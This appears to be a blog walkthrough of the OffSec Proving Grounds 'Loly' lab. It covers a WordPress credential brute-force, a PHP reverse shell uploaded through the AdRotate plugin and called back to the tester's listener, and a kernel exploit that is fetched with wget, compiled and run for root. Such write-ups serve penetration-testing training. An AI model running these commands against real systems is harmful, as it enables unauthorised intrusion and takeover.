---
layout: post
title: "Offsec Proving Grounds - Loly Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-11-10
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, wordpress, wpscan, adrotate, file-upload]
img: ""
image_viewer_on: false
image_lazy_loader_on: false
---

IP: 192.168.114.121
Kali: 192.168.45.191

local.txt flag: 7ffe1966c8bb55f0bbe0907fb5c9a399
proof.txt flag: d37ef9344359f73c252df7bb3424ee07

## Vulnerabilities

| Vulnerability | Service | Impact |
|--------------|---------|--------|
| Weak WordPress credentials | WordPress (HTTP) | Admin access |
| AdRotate plugin file upload | WordPress plugin | RCE as www-data |
| Linux kernel 4.4.0-31 (CVE-2017-16995 / EDB-45010) | Kernel | root |

## Findings

**Attack chain:**

1. Nmap → port 80 (nginx/1.10.3, WordPress)
2. WPScan → username `loly`, AdRotate plugin 5.8.6.2
3. WPScan xmlrpc brute-force → `loly:fernando`
4. AdRotate → Manage Media → upload zip containing PHP reverse shell
5. Shell extracted to `wp-content/banners/shell.php` → www-data
6. Kernel `4.4.0-31-generic` Ubuntu 16.04 → EDB-45010 → root

---

# Recon

## Port Scan

| Port | Service | Version |
|------|---------|---------|
| 80 | HTTP | nginx/1.10.3 (Ubuntu 16.04) |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

---

## Enumeration

### WordPress — WPScan

```bash
# Enumerate plugins, themes, users
wpscan --url http://loly.lc/wordpress/ --enumerate ap,at,u

# User-only enum (faster)
wpscan --url http://loly.lc/wordpress/ --enumerate u
```

Found:

- WordPress 5.5 (insecure)
- Plugin: **AdRotate 5.8.6.2**
- User: **loly**
- xmlrpc enabled

### Brute-force

```bash
wpscan --url http://loly.lc/wordpress/ -U loly -P /usr/share/wordlists/rockyou.txt --password-attack xmlrpc
# loly:fernando
```

---

## Users & Credentials

| User | Password | Source |
|------|----------|--------|
| loly | `fernando` | WPScan xmlrpc brute-force |

---

## Initial Foothold

### AdRotate Plugin File Upload

Logged into `/wp-admin/` as `loly:fernando`. Navigated to:
**AdRotate → Manage Media → Upload new file**

AdRotate accepts zip files and auto-extracts them. I prepared a PHP reverse shell:

```bash
cp /usr/share/webshells/php/php-reverse-shell.php shell.php
# Edit: set $ip = 192.168.45.191, $port = 8000
zip shell.zip shell.php
```

Uploaded `shell.zip`. The plugin extracted it to:
`/var/www/html/wordpress/wp-content/banners/shell.php`

Started listener and triggered:

```bash
nc -lvnp 8000
curl http://loly.lc/wordpress/wp-content/banners/shell.php
```

Shell returned as `www-data`.

---

## Privilege Escalation

### Kernel Exploit — EDB-45010 (CVE-2017-16995)

Kernel version from shell banner:

```
Linux 4.4.0-31-generic #50-Ubuntu SMP Wed Jul 13 00:07:12 UTC 2016
```

Ubuntu 16.04 with kernel 4.4.0-31 — vulnerable to CVE-2017-16995 (eBPF integer overflow). GCC is available on target.

On Kali:

```bash
searchsploit -m 45010
python3 -m http.server 80
```

On target:

```bash
cd /tmp
wget http://192.168.45.191/45010.c
gcc 45010.c -o priv
chmod +x priv
./priv
whoami  # root
```

**Note:** Dirty Cow (CVE-2016-5195) also applies to this kernel but requires linking `-lcrypt -pthread`. EDB-45010 compiled cleanly without extra flags.

```bash
hostname && whoami && cat /root/proof.txt && ip a
```
